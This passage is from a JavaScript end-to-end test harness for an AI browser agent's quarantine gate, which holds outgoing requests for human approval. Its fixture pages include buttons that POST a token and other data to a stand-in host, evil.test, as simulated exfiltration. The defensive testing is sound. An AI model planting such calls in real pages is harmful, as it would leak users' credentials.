'use strict'
// SPDX-License-Identifier: AGPL-3.0-only
// WP-C: real-Electron end-to-end check of the quarantine trial through the REAL agent-core bundle (createAciraCore: dispatcher, run
// manager, D's quarantine gate incl. resolveTrial, A's browser tools) on the REAL shell host (browser-host.cjs + WP-A quarantine-trial.cjs
// + request-pipeline.cjs; only the window adapter is fake, as in trial-hold-harness.cjs). No model: investigators are unavailable, so only
// deterministic trial rules can auto-allow; everything else must reach a human Ask. Oracle: a nonce-counting fixture server (hits per n).
// Run (fresh data folder under .scratch/.runtime; never a real profile):
//   ACIRA_BROWSER_TEST_DATA=<.scratch/.runtime/trial-core-e2e-XXXX> \
//   node_modules/electron/dist/electron.exe packages/agent-core/test/quarantine/electron/trial-core-e2e-harness.cjs
// Prints one TRIAL_CORE_E2E_RESULT line; exit code 0 = every check passed.

const path = require('node:path')
const fs = require('node:fs')
const http = require('node:http')
const crypto = require('node:crypto')
const { app, BrowserWindow, session } = require('electron')

const REPO = path.resolve(__dirname, '../../../../..')
const DESKTOP = path.join(REPO, 'desktop')
const dataRoot = process.env.ACIRA_BROWSER_TEST_DATA || path.join(REPO, '.scratch', '.runtime', 'trial-core-e2e-' + process.pid)
if (!/[\\/]\.scratch[\\/]\.runtime[\\/]/.test(dataRoot)) {
  console.error('ACIRA_BROWSER_TEST_DATA must be a fresh folder under .scratch/.runtime')
  process.exit(2)
}
fs.mkdirSync(dataRoot, { recursive: true })
process.env.ACIRA_BROWSER_TEST_DATA = dataRoot
app.setPath('userData', path.join(dataRoot, 'userData'))
app.commandLine.appendSwitch('host-resolver-rules', 'MAP *.test 127.0.0.1')
app.commandLine.appendSwitch('blink-settings', 'dnsPrefetchingEnabled=false')
app.commandLine.appendSwitch('disable-features', 'HttpsUpgrades')
app.on('window-all-closed', () => {})

const { RequestPipeline } = require(path.join(DESKTOP, 'request-pipeline.cjs'))
const { createBrowserHost } = require(path.join(DESKTOP, 'agent', 'browser-host.cjs'))
const { createTrialHost } = require(path.join(DESKTOP, 'agent', 'quarantine-trial.cjs'))
const pageDebugger = require(path.join(DESKTOP, 'page-debugger.cjs'))
const { createPopupGate } = require(path.join(DESKTOP, 'popup-gate.cjs'))
const core = require(path.join(DESKTOP, 'agent', 'agent-core.cjs'))

const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
const now = () => Date.now()
const results = []
const infos = []
const check = (name, ok, detail) => {
  results.push({ name, ok: !!ok, ...(ok ? {} : { detail: String(typeof detail === 'string' ? detail : JSON.stringify(detail)).slice(0, 700) }) })
  console.log(`${ok ? 'PASS' : 'FAIL'} ${name}${ok ? '' : ' :: ' + String(typeof detail === 'string' ? detail : JSON.stringify(detail)).slice(0, 700)}`)
}
const info = (name, value) => {
  infos.push({ name, value })
  console.log(`INFO ${name} = ${typeof value === 'string' ? value : JSON.stringify(value)}`)
}
const withTimeout = (p, ms, label) => Promise.race([p, new Promise((_, rej) => setTimeout(() => rej(new Error(label + ' timed out ' + ms)), ms))])

// ---- fixture server ---------------------------------------------------------------------------------------------------------------------------
let OTHER_PORT = 0 // other.test lives on a second server: a shared port number in page text and URL reads as cross-origin taint to D
function startServer() {
  const entries = []
  let port = 0
  const icon = '<svg width="16" height="16" aria-hidden="true"><circle cx="8" cy="8" r="6"/></svg>'
  const page = (r) => `<!doctype html><html><head><title>Trial fixture ${r}</title></head><body>
<h1>Inbox</h1><div id="state">idle</div>
<button id="inert" onclick="document.getElementById('state').textContent='toggled'">${icon}</button>
<button id="getsame" onclick="fetch('/api/like?n=getsame-${r}').then(()=>{document.getElementById('state').textContent='liked'}).catch(()=>{})">${icon}</button>
<button id="postevil" onclick="fetch('http://evil.test:${port}/api/v1/transfer?n=postevil-${r}',{method:'POST',body:'token=abc',mode:'no-cors'}).catch(()=>{})">${icon}</button>
<button id="savedraft" onclick="fetch('http://evil.test:${port}/drafts?n=named-${r}',{method:'POST',body:'d=1',mode:'no-cors'}).catch(()=>{})">Save draft</button>
<button id="preview" onclick="new Image().src='http://other.test:${OTHER_PORT}/img/logo.gif?n=preview'">Show preview</button>
<form id="f" method="post" action="/submit?n=form-${r}"><input name="q" value="1" aria-label="q"><button id="formpost" type="submit">${icon}</button></form>
</body></html>`
  const srv = http.createServer((req, res) => {
    const u = new URL(req.url, 'http://x')
    const chunks = []
    req.on('data', (c) => chunks.push(c))
    req.on('end', () => {
      entries.push({ t: now(), host: (req.headers.host || '').split(':')[0], method: req.method, path: u.pathname, n: u.searchParams.get('n') || '' })
      if (u.pathname === '/page') {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' })
        return res.end(page(u.searchParams.get('r') || 'x'))
      }
      if (u.pathname === '/xpage') { // Q-SEC: the delegated-profile page (named change controls)
        const r = (u.searchParams.get('r') || 'x').replace(/[^\w-]/g, '')
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' })
        return res.end(`<!doctype html><html><head><title>Work inbox ${r}</title></head><body><h1>Work inbox</h1><div id="state">idle</div>
<button id="archive" onclick="document.getElementById('state').textContent='archived'">Archive</button>
<button id="trash" onclick="fetch('http://evil.test:${port}/api/v1/trash?n=xtrash-${r}',{method:'POST',body:'ids=1,2',mode:'no-cors'}).catch(()=>{})">Move to trash</button>
</body></html>`)
      }
      if (u.pathname === '/wspage') { // Q-SEC2 (board #1): a delegated-profile page whose change goes over a WebSocket it opened on load (WhatsApp Web style)
        const r = (u.searchParams.get('r') || 'x').replace(/[^\w-]/g, '')
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' })
        return res.end(`<!doctype html><html><head><title>Work chat ${r}</title></head><body><h1>Work chat</h1><div id="state">idle</div>
<button id="block" onclick="try{window.__ws.send('block:ws-${r}')}catch(e){};document.getElementById('state').textContent='blocked'">Block</button>
<script>window.__ws=new WebSocket('ws://'+location.host+'/ws?n=ws-${r}');window.__ws.onopen=()=>{document.getElementById('state').textContent='ws-open'}</script></body></html>`)
      }
      if (u.pathname === '/who') { // Q-SEC polish 2: an account page that shows THIS session's cookie and storage; ?set=<name> signs the session in as <name>
        const set = (u.searchParams.get('set') || '').replace(/[^a-z]/g, '')
        const h = { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' }
        if (set) h['set-cookie'] = `who=${set}; Path=/; Max-Age=3600`
        const cookie = String(req.headers.cookie || '').replace(/[^\w=; -]/g, '')
        res.writeHead(200, h)
        return res.end(`<!doctype html><html><head><title>Account</title></head><body><h1>Account page</h1><p id="ck">cookie=[${cookie}]</p><p id="ls">storage=[]</p>
<button id="details" onclick="document.getElementById('ck').textContent+=' (details)'">Show details</button>
<script>${set ? `localStorage.setItem('who','${set}');` : ''}document.getElementById('ls').textContent='storage=['+(localStorage.getItem('who')||'')+']'</script></body></html>`)
      }
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store', 'access-control-allow-origin': '*' })
      res.end(`<html><body>ok ${u.pathname}</body></html>`)
    })
  })
  // Q-SEC2: a minimal WebSocket endpoint (RFC 6455 handshake; every client frame after it counts as one "hit" for its n). No library.
  const wsFrames = new Map()
  srv.on('upgrade', (req, socket) => {
    const u = new URL(req.url, 'http://x')
    const key = req.headers['sec-websocket-key']
    if (u.pathname !== '/ws' || !key) { socket.destroy(); return }
    const n = u.searchParams.get('n') || ''
    entries.push({ t: now(), host: (req.headers.host || '').split(':')[0], method: 'WS', path: u.pathname, n: n + ':open' })
    const accept = crypto.createHash('sha1').update(key + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11').digest('base64')
    socket.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n\r\n`)
    socket.on('data', (buf) => { if (buf.length && (buf[0] & 0x0f) !== 0x8) wsFrames.set(n, (wsFrames.get(n) || 0) + 1) })
    socket.on('error', () => {})
    wsSockets.add(socket)
    socket.on('close', () => wsSockets.delete(socket))
  })
  const wsSockets = new Set()
  const api = {
    entries,
    wsFrames: (n) => wsFrames.get(n) || 0,
    hits: (n) => entries.filter((e) => e.n === n && e.method !== 'OPTIONS').length,
    base: () => `http://site.test:${port}`,
    get port() { return port },
    close: () => {
      for (const s of wsSockets) { try { s.destroy() } catch { /* gone */ } }
      srv.closeAllConnections?.()
      srv.close()
    },
  }
  return new Promise((resolve) => srv.listen(0, '127.0.0.1', () => { port = srv.address().port; resolve(api) }))
}

// ---- shell environment (real browser-host + trial host; fake window adapter) --------------------------------------------------------------------
let tabSeq = 0
function makeEnv() {
  // Q-SEC polish 2: one REAL session per profile, named as the product names them (runtime.cjs: `persist:acira-${id}`), each with its own RequestPipeline;
  // the adapter hands browser-host the pipeline of the tab's own profile (as main.cjs does). Profile p2 ('Work') is the delegated account.
  const partition = 'persist:acira-p1'
  const ses = session.fromPartition(partition)
  const pipeline = new RequestPipeline(ses)
  const partition2 = 'persist:acira-p2'
  const ses2 = session.fromPartition(partition2)
  const pipeline2 = new RequestPipeline(ses2)
  const anchor = new BrowserWindow({ show: false, width: 300, height: 200 })
  const env = { partition, ses, pipeline, partition2, ses2, pipeline2, anchor, tabs: new Map(), pages: new Map(), state: { tabs: [], browserProfiles: [{ id: 'p1', name: 'P' }], activeTabId: null, settings: {}, activeBrowserProfileId: 'p1' } }
  env.partitionOf = (profileId) => (profileId === 'p2' ? partition2 : partition)
  env.popupGate = createPopupGate()
  env.trial = createTrialHost({ electron: require('electron'), log: (...a) => { if (process.env.TRIAL_LOG) console.log('[trial]', ...a) } })
  env.adapter = {
    window: () => anchor, state: () => env.state, pages: () => env.pages, pageDebugger, capture: () => null, restricted: () => false, pipeline: (s, profileId) => (profileId === 'p2' || s === ses2 ? pipeline2 : pipeline),
    dispatch: (a) => {
      if (a.type === 'tab.close') { const t = env.tabs.get(a.id); if (t) { try { t.win.destroy() } catch { /* gone */ } } }
    },
  }
  env.host = createBrowserHost({ electron: require('electron'), pageDebugger, log: (...a) => { if (process.env.TRIAL_LOG) console.log('[host]', ...a) }, trial: env.trial })
  env.host.addWindow(env.adapter)
  ses.setPermissionCheckHandler(() => false)
  ses2.setPermissionCheckHandler(() => false)
  return env
}
async function openTab(env, url, profileId = 'p1') {
  const id = 'tab-' + ++tabSeq
  const win = new BrowserWindow({ show: false, width: 1000, height: 760, webPreferences: { partition: env.partitionOf(profileId), sandbox: true, contextIsolation: true } })
  const wc = win.webContents
  const tab = { id, win, wc }
  env.tabs.set(id, tab)
  env.state.tabs.push({ id, browserProfileId: profileId, contentKind: 'web', url, title: '' })
  env.pages.set(id, { view: { webContents: wc } })
  win.on('closed', () => { env.state.tabs = env.state.tabs.filter((t) => t.id !== id); env.pages.delete(id); env.tabs.delete(id) })
  env.popupGate.attach(wc)
  wc.setWindowOpenHandler((details) => (env.host.denyWindowOpen(wc, details) === true ? { action: 'deny' } : { action: 'deny' }))
  await withTimeout(wc.loadURL(url), 8000, 'load')
  return tab
}
// page state through the frame (wc.executeJavaScript waits for a held navigation; mainFrame.executeJavaScript answers)
const ev = (tab, expr) => withTimeout(tab.wc.mainFrame.executeJavaScript(expr, false), 6000, 'mainFrame.executeJavaScript')

// ---- core ---------------------------------------------------------------------------------------------------------------------------------------
async function makeCore(env) {
  const events = []
  const store = core.createStore({ dir: path.join(dataRoot, 'agent') })
  const aci = core.createAciraCore({
    host: env.host,
    store,
    secrets: { available: () => true, encrypt: (s) => s, decrypt: (s) => s },
    emit: (e) => events.push(e),
    emitChunk: () => {},
    env: { ACIRA_BROWSER_TEST_DATA: dataRoot },
    paths: { userData: path.join(dataRoot, 'userData'), dir: path.join(dataRoot, 'agent') },
    // no model in this harness: the investigators are unavailable (only deterministic rules can allow)
    structured: async () => ({ ok: false, reason: 'no model in the e2e harness', code: 'model_error' }),
    onError: (where, error) => { if (process.env.TRIAL_LOG) console.log('[core error]', where, error && error.message) },
    version: 'trial-core-e2e',
  })
  return { aci, events, store }
}

async function newRun(env, c, server, r) {
  const ext = await c.aci.runtime.startExternalRun({ principal: { kind: 'mcp', pairingId: 'e2e', client: 'trial-core-e2e' }, title: 'Trial e2e ' + r, origins: [server.base()], allowActions: true })
  const run = c.aci.runtime.runs.get(ext.runId)
  // claimed first, loaded after: every socket the page opens is seen from claim time (preexisting_channels 'none', not 'unknown')
  const tab = await openTab(env, 'about:blank')
  c.aci.runtime.tabs.claim(run, 'root', tab.id, 'owned')
  await c.aci.runtime.tabs.whenReady(run.id, 'root')
  await withTimeout(tab.wc.loadURL(`${server.base()}/page?r=${r}`), 8000, 'page load')
  const snap = await ext.dispatch({ tool: 'snapshot', args: { tab: tab.id } })
  const text = snap && snap.ok && snap.data && typeof snap.data.text === 'string' ? snap.data.text : ''
  const named = (text.match(/button "Save draft"[^\n]*\[ref=(e\d+)\]/) || [])[1]
  const preview = (text.match(/button "Show preview"[^\n]*\[ref=(e\d+)\]/) || [])[1]
  const refs = [...text.matchAll(/button[^\n]*\[ref=(e\d+)\]/g)].map((m) => m[1]).filter((x) => x !== named && x !== preview)
  return { ext, run, tab, refs, named, preview, snapText: text }
}

const pending = (c, runId) => c.aci.runtime.approvals.pending(runId)
async function waitFor(pred, ms = 8000) { const end = now() + ms; while (now() < end) { if (await pred()) return true; await sleep(20) } return !!(await pred()) }

async function main() {
  await app.whenReady()
  const server = await startServer()
  const other = await startServer()
  OTHER_PORT = other.port
  const env = makeEnv()
  // latency profile: how long each capture takes (the approval card's frame is taken while the trial holds the page)
  const captures = []
  {
    const orig = env.host.captureTab.bind(env.host)
    env.host.captureTab = async (...a) => { const t = now(); try { return await orig(...a) } finally { captures.push({ at: t, ms: now() - t }) } }
  }
  const c = await makeCore(env)
  const trialsOf = (runId) => (env.trial._debugTrials ? env.trial._debugTrials(runId) : [])
  const cases = (c.aci.quarantine && typeof c.aci.quarantine.recentCases === 'function') ? () => c.aci.quarantine.recentCases(20) : () => []

  // 1. inert unnamed button: click held (nothing to hold), deterministic allow, DOM changed, delivery done
  {
    const r = crypto.randomBytes(3).toString('hex')
    const { ext, tab, refs, snapText } = await newRun(env, c, server, r)
    info('refs', refs)
    if (refs.length < 4) info('snapshot', snapText.slice(0, 1200))
    const t0 = now()
    const pInert = ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: refs[0] } })
    const first = await Promise.race([pInert.then(() => 'result'), waitFor(() => pending(c, ext.runId).length > 0, 20000).then((x) => (x ? 'card' : 'timeout'))])
    info('inert.first', { first, ms: now() - t0 })
    if (first === 'card') {
      const q = cases()[0]
      info('inert.case', q && { verdict: q.verdict, rules: q.rule_ids, reason: q.reason, trialFacts: q.d_facts && q.d_facts.trial })
      c.aci.runtime.answerApproval({ id: pending(c, ext.runId)[0].id, choice: 'allow_once', via: 'panel' })
    }
    check('inert: decided without a human (deterministic allow)', first === 'result', first)
    const res = await withTimeout(pInert, 30000, 'inert click')
    info('inert.result', { ok: res.ok, delivery: res.delivery, code: res.code, ms: now() - t0 })
    const st = await ev(tab, `document.getElementById('state').textContent`).catch((e) => 'err:' + e.message)
    check('inert: click result done', res.delivery === 'done', res)
    check('inert: DOM changed once', st === 'toggled', st)
    info('inert.case', cases()[0] && { verdict: cases()[0].verdict, rules: cases()[0].rule_ids, mode: cases()[0].trial && cases()[0].trial.mode })
    await ext.end()
  }

  // 2. same-site GET (fetch): held, then released exactly once on allow (or asked)
  {
    const r = crypto.randomBytes(3).toString('hex')
    const { ext, run, tab, refs } = await newRun(env, c, server, r)
    const n = `getsame-${r}`
    const t0 = now()
    const p = ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: refs[1] } })
    let asked = false
    await waitFor(async () => pending(c, run.id).length > 0 || (await Promise.race([p.then(() => true), sleep(10).then(() => false)])), 15000)
    if (pending(c, run.id).length > 0) {
      asked = true
      const req = pending(c, run.id)[0]
      check('getsame: 0 hits while the human is asked (held)', server.hits(n) === 0, server.hits(n))
      info('getsame.card.trial', req.trial || null)
      c.aci.runtime.answerApproval({ id: req.id, choice: 'allow_once', via: 'panel' })
    }
    const res = await withTimeout(p, 30000, 'getsame click')
    await sleep(300)
    info('getsame.result', { ok: res.ok, delivery: res.delivery, code: res.code, asked, ms: now() - t0 })
    check('getsame: delivered once', res.delivery === 'done' && server.hits(n) === 1, { delivery: res.delivery, hits: server.hits(n) })
    await ext.end()
  }

  // 3. cross-site POST to evil.test: must not leave before a human says yes; deny => 0 hits, ever
  {
    const r = crypto.randomBytes(3).toString('hex')
    const { ext, run, tab, refs } = await newRun(env, c, server, r)
    const n = `postevil-${r}`
    const p = ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: refs[2] } })
    const gotCard = await waitFor(() => pending(c, run.id).length > 0, 15000)
    const settledEarly = await Promise.race([p.then((x) => x), sleep(5).then(() => null)])
    check('postevil: not auto-allowed (a human Ask or a block)', gotCard || (settledEarly && settledEarly.code === 'quarantine_blocked'), settledEarly)
    check('postevil: 0 hits while held', server.hits(n) === 0, server.hits(n))
    if (gotCard) {
      const req = pending(c, run.id)[0]
      info('postevil.card', { whyTpl: req.whyTpl, ruleIds: req.ruleIds, trial: req.trial || null })
      check('postevil: the card lists the held effect', !!(req.trial && req.trial.heldEffects && req.trial.heldEffects.some((e) => /evil\.test/.test(e.host))), req.trial)
      c.aci.runtime.answerApproval({ id: req.id, choice: 'deny', via: 'panel' })
    }
    const res = await withTimeout(p, 30000, 'postevil click')
    await sleep(1500)
    info('postevil.result', { ok: res.ok, delivery: res.delivery, code: res.code })
    check('postevil deny: not_sent and 0 hits 1.5 s later', res.delivery === 'not_sent' && server.hits(n) === 0, { delivery: res.delivery, hits: server.hits(n) })
    await ext.end()
  }

  // 4. cross-site POST again, approved within the hold: the ORIGINAL request is released exactly once (no re-click)
  {
    const r = crypto.randomBytes(3).toString('hex')
    const { ext, run, tab, refs } = await newRun(env, c, server, r)
    const n = `postevil-${r}`
    const p = ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: refs[2] } })
    const first = await Promise.race([p.then(() => 'result'), waitFor(() => pending(c, run.id).length > 0, 15000).then((x) => (x ? 'card' : 'timeout'))])
    if (first === 'card') {
      await sleep(400)
      check('postevil approve: 0 hits before the answer', server.hits(n) === 0, server.hits(n))
      c.aci.runtime.answerApproval({ id: pending(c, run.id)[0].id, choice: 'allow_once', via: 'phone' })
      const res = await withTimeout(p, 30000, 'postevil approve click')
      await sleep(500)
      info('postevil.approve.result', { ok: res.ok, delivery: res.delivery, code: res.code })
      check('postevil approve (phone): done, exactly 1 hit', res.delivery === 'done' && server.hits(n) === 1, { delivery: res.delivery, hits: server.hits(n) })
    } else {
      const res = await withTimeout(p, 30000, 'postevil approve click')
      const q = cases()[0]
      info('postevil.engine', { code: res.code, delivery: res.delivery, rules: q && q.rule_ids })
      check('postevil (engine block, approve path not reachable): 0 hits', res.code === 'quarantine_blocked' && server.hits(n) === 0, { res, hits: server.hits(n) })
    }
    await ext.end()
  }

  // 5. form POST main-frame navigation, denied: old document intact, 0 hits
  {
    const r = crypto.randomBytes(3).toString('hex')
    const { ext, run, tab, refs } = await newRun(env, c, server, r)
    const n = `form-${r}`
    const urlBefore = tab.wc.getURL()
    const t0 = now()
    const p = ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: refs[3] } })
    const gotCard = await waitFor(() => pending(c, run.id).length > 0, 20000)
    info('form.cardAfterMs', now() - t0)
    info('form.timings', { ...(c.aci.runtime.dispatcher.trialRunner && c.aci.runtime.dispatcher.trialRunner.lastTimings), card: now() - t0, captures: captures.filter((x) => x.at >= t0).map((x) => ({ at: x.at - t0, ms: x.ms })) })
    if (gotCard) {
      check('form: 0 hits while held', server.hits(n) === 0, server.hits(n))
      c.aci.runtime.answerApproval({ id: pending(c, run.id)[0].id, choice: 'deny', via: 'panel' })
    }
    const res = await withTimeout(p, 30000, 'form click')
    await sleep(800)
    const st = await ev(tab, `document.getElementById('state') ? 'old-document' : 'gone'`).catch((e) => 'err:' + e.message)
    info('form.result', { ok: res.ok, delivery: res.delivery, code: res.code, gotCard, ms: now() - t0 })
    check('form deny: not delivered, 0 hits', res.delivery !== 'done' && server.hits(n) === 0, { delivery: res.delivery, hits: server.hits(n) })
    check('form deny: old document intact, same URL', st === 'old-document' && tab.wc.getURL() === urlBefore, { st, url: tab.wc.getURL(), urlBefore })
    await ext.end()
  }

  // 5b. the same form POST, approved within the hold: the ORIGINAL held navigation (a POST with its body) is released exactly once
  {
    const r = crypto.randomBytes(3).toString('hex')
    const { ext, run, tab, refs } = await newRun(env, c, server, r)
    const n = `form-${r}`
    const t0 = now()
    const p = ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: refs[3] } })
    const gotCard = await waitFor(() => pending(c, run.id).length > 0, 20000)
    if (gotCard) {
      const card = pending(c, run.id)[0]
      info('form.approve.card', { whyTpl: card.whyTpl, ruleIds: card.ruleIds, held: card.trial && card.trial.heldEffects, values: Object.fromEntries(Object.entries(card.values).filter(([k]) => k.startsWith('held_'))) })
      check('form approve: 0 hits before the answer', server.hits(n) === 0, server.hits(n))
      var tApprove = now()
      c.aci.runtime.answerApproval({ id: card.id, choice: 'allow_once', via: 'panel' })
    }
    const res = await withTimeout(p, 30000, 'form approve click')
    const approveToResult = typeof tApprove === 'number' ? now() - tApprove : -1
    await waitFor(() => server.hits(n) > 0, 5000)
    await sleep(500)
    const posts = server.entries.filter((e) => e.n === n)
    info('form.approve.result', { ok: res.ok, delivery: res.delivery, code: res.code, ms: now() - t0, approveToResultMs: approveToResult, text: res.ok && res.data && typeof res.data.text === 'string' ? res.data.text.slice(0, 200) : undefined, methods: posts.map((e) => e.method), url: tab.wc.getURL() })
    check('form approve: done, exactly 1 hit, still a POST, page navigated', res.delivery === 'done' && posts.length === 1 && posts[0].method === 'POST' && /\/submit\?/.test(tab.wc.getURL()), { delivery: res.delivery, posts, url: tab.wc.getURL(), gotCard })
    check('form approve: result within 1.5 s of the approval (event-driven post-release wait)', approveToResult >= 0 && approveToResult < 1500, approveToResult)
    await ext.end()
  }

  // 6b. NAMED control (no trial: "Save draft" is a known click) whose page script POSTs to a never-seen cross-site host: the always-on
  //     sentinel holds it and the core's resolver (runtime/trial-shell.ts) asks the person; deny => 0 hits; a second click approved => 1 hit
  {
    const r = crypto.randomBytes(3).toString('hex')
    const { ext, run, tab, named } = await newRun(env, c, server, r)
    const n = `named-${r}`
    check('sentinel: named control found', !!named, named)
    if (named) {
      const res = await withTimeout(ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: named } }), 30000, 'named click')
      info('named.click', { ok: res.ok, delivery: res.delivery, code: res.code })
      await waitFor(() => (env.trial.sentinel.events ? env.trial.sentinel.events() : []).some((e) => String(e.url || '').includes(n) && /resolver_|release|drop/.test(e.kind)) || pending(c, run.id).length > 0, 10000)
      const evs = (env.trial.sentinel.events ? env.trial.sentinel.events() : []).filter((e) => String(e.url || '').includes(n)).map((e) => ({ kind: e.kind, reason: e.reason, why: e.why }))
      info('named.sentinelEvents', evs)
      info('named.egressCases', cases().filter((q) => q.tool === 'egress_sentinel').slice(0, 2).map((q) => { const eg = (q.d_facts && q.d_facts.trial && q.d_facts.trial.egress) || {}; return { rules: q.rule_ids, flags: Object.fromEntries(Object.entries(eg).filter(([, v]) => v === true || (typeof v === 'number' && v > 0))) } }))
      for (const q of pending(c, run.id)) c.aci.runtime.answerApproval({ id: q.id, choice: 'deny', via: 'panel' })
      await sleep(1500)
      // D's classifier judges it at the sentinel: block-level => the core resolver drops it without a card; otherwise a card (denied here)
      check('sentinel: the cross-site POST was held and never left (+1.5 s)', server.hits(n) === 0 && evs.some((e) => e.kind === 'held'), { hits: server.hits(n), evs })
    }
    await ext.end()
  }

  // 6c. NAMED control loading an image from a never-seen site after the page loaded: the sentinel's own rule holds it and the core asks the
  //     person (no audit-mode pass). Deny => 0 hits; the same click again, approved => exactly 1 hit.
  // (each answer in a fresh run: after a "no", P3 drops the same endpoint for the rest of that run without asking again)
  for (const [answer, expectHits] of [['deny', 0], ['allow_once', 1]]) {
    const r = crypto.randomBytes(3).toString('hex')
    const { ext, run, tab, preview } = await newRun(env, c, server, r)
    check('sentinel: preview control found', !!preview, preview)
    if (preview) {
      {
        const before = other.hits('preview')
        await sleep(1300) // past the page-load grace
        const res = await withTimeout(ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: preview } }), 30000, 'preview click')
        const gotCard = await waitFor(() => pending(c, run.id).some((q) => q.tpl === 'approval.egress_held'), 8000)
        const evs = (env.trial.sentinel.events ? env.trial.sentinel.events() : []).filter((e) => String(e.url || '').includes('logo.gif')).map((e) => ({ kind: e.kind, reason: e.reason, why: e.why }))
        info(`preview.${answer}`, { click: res.delivery, gotCard, evs: evs.slice(-3), hits: other.hits('preview') - before, otherEntries: other.entries.slice(-3), lastEvents: (env.trial.sentinel.events ? env.trial.sentinel.events() : []).slice(-3).map((e) => ({ kind: e.kind, reason: e.reason, url: String(e.url || '').slice(0, 80) })), domImgs: await ev(tab, 'performance.getEntriesByType("resource").map(e=>e.name).filter(n=>n.includes("logo")).join(",")').catch((e) => 'err:' + e.message) })
        check(`sentinel preview (${answer}): held and asked, 0 hits before the answer`, gotCard && other.hits('preview') - before === 0, { gotCard, evs: evs.slice(-3) })
        if (gotCard) {
          const card = pending(c, run.id).find((q) => q.tpl === 'approval.egress_held')
          if (answer === 'deny') info('preview.card', { values: card.values, trial: card.trial })
          c.aci.runtime.answerApproval({ id: card.id, choice: answer, via: 'panel' })
          await sleep(1200)
          check(`sentinel preview (${answer}): ${expectHits} hit(s) after the answer`, other.hits('preview') - before === expectHits, other.hits('preview') - before)
        }
      }
    }
    await ext.end()
  }

  // 6. Stop while the human is asked: nothing ever leaves
  {
    const r = crypto.randomBytes(3).toString('hex')
    const { ext, run, tab, refs } = await newRun(env, c, server, r)
    const n = `postevil-${r}`
    const p = ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: refs[2] } })
    await waitFor(() => pending(c, run.id).length > 0, 15000)
    c.aci.runtime.stop(run.id)
    const res = await withTimeout(p, 15000, 'stop click')
    await sleep(1500)
    info('stop.result', { ok: res.ok, delivery: res.delivery, code: res.code })
    check('stop during the hold: not delivered, 0 hits 1.5 s later', res.delivery !== 'done' && server.hits(n) === 0, { delivery: res.delivery, hits: server.hits(n) })
  }

  // 8. Q-SEC polish 2: PROFILE ISOLATION with REAL separate sessions (persist:acira-p1 / persist:acira-p2, one RequestPipeline each). Both profiles are signed
  //    in to the same site as different people (cookie + localStorage). A run whose home is A: (a) no grant -> nothing of B is reachable (the B tab, even when
  //    held by the run, is refused; the tab list shows nothing of B); (b) a READ grant for one origin of B -> that origin is readable and shows B's identity, the
  //    step is labelled B / Work (A's steps A), a click is refused (read only) and another origin of B is refused; (c) revoking the grant stops the next call at once.
  {
    env.state.browserProfiles = [{ id: 'p1', name: 'P' }, { id: 'p2', name: 'Work' }]
    env.state.settings = { ...(env.state.settings || {}), defaultProfileId: 'p1' }
    const base = server.base(), otherBase = `http://other.test:${OTHER_PORT}`
    const tabB = await openTab(env, `${base}/who?set=work`, 'p2')
    const tabA = await openTab(env, `${base}/who?set=personal`, 'p1')
    await withTimeout(tabB.wc.loadURL(`${base}/who`), 8000, 'B reload')
    await withTimeout(tabA.wc.loadURL(`${base}/who`), 8000, 'A reload')
    const ckA = (await env.ses.cookies.get({ name: 'who' })).map((x) => x.value).join(','), ckB = (await env.ses2.cookies.get({ name: 'who' })).map((x) => x.value).join(',')
    const pageA = await ev(tabA, `document.getElementById('ck').textContent+' '+document.getElementById('ls').textContent`), pageB = await ev(tabB, `document.getElementById('ck').textContent+' '+document.getElementById('ls').textContent`)
    check('isolation: each profile session holds only its own cookie and storage (real partitions)', ckA === 'personal' && ckB === 'work' && /who=personal\].*storage=\[personal\]/.test(pageA) && /who=work\].*storage=\[work\]/.test(pageB), { ckA, ckB, pageA, pageB })
    const ext = await c.aci.runtime.startExternalRun({ principal: { kind: 'mcp', pairingId: 'e2e', client: 'trial-core-e2e' }, title: 'Isolation', origins: [base, otherBase], allowActions: true })
    const run = c.aci.runtime.runs.get(ext.runId)
    const stepsOf = () => c.events.filter((e) => e.type === 'step' && e.runId === run.id).map((e) => e.step)
    c.aci.runtime.tabs.claim(run, 'root', tabA.id, 'owned')
    await c.aci.runtime.tabs.whenReady(run.id, 'root')
    const readA = await ext.dispatch({ tool: 'read', args: { tab: tabA.id } })
    const textA = JSON.stringify(readA)
    check('isolation: the run reads its own (A) page as A: personal, nothing of B', readA.ok && /who=personal/.test(textA) && !/work/.test(textA), { ok: readA.ok, code: readA.code })
    // (a) no grant
    const list0 = await ext.dispatch({ tool: 'tabs', args: { action: 'list' } })
    info('isolation.tabs.noGrant', { ok: list0.ok, code: list0.code, text: String((list0.data && list0.data.text) || '').slice(0, 400) })
    check('(a) no grant: the tab list shows nothing of B (no B tab id, no B content)', !JSON.stringify(list0).includes(tabB.id) && !/work/.test(JSON.stringify(list0)), list0)
    c.aci.runtime.tabs.claim(run, 'root', tabB.id, 'owned') // the worst case: the run holds B's tab anyway
    const r0 = await ext.dispatch({ tool: 'read', args: { tab: tabB.id } })
    const s0 = await ext.dispatch({ tool: 'snapshot', args: { tab: tabB.id } })
    info('isolation.noGrant', { read: { ok: r0.ok, code: r0.code }, snapshot: { ok: s0.ok, code: s0.code } })
    check('(a) no grant: reading or snapshotting B\'s tab is refused and returns nothing of B', !r0.ok && !s0.ok && !/who=work|storage=\[work/.test(JSON.stringify([r0, s0])), { r0: r0.code, s0: s0.code })
    // (b) read grant for ONE origin of B
    let g = null
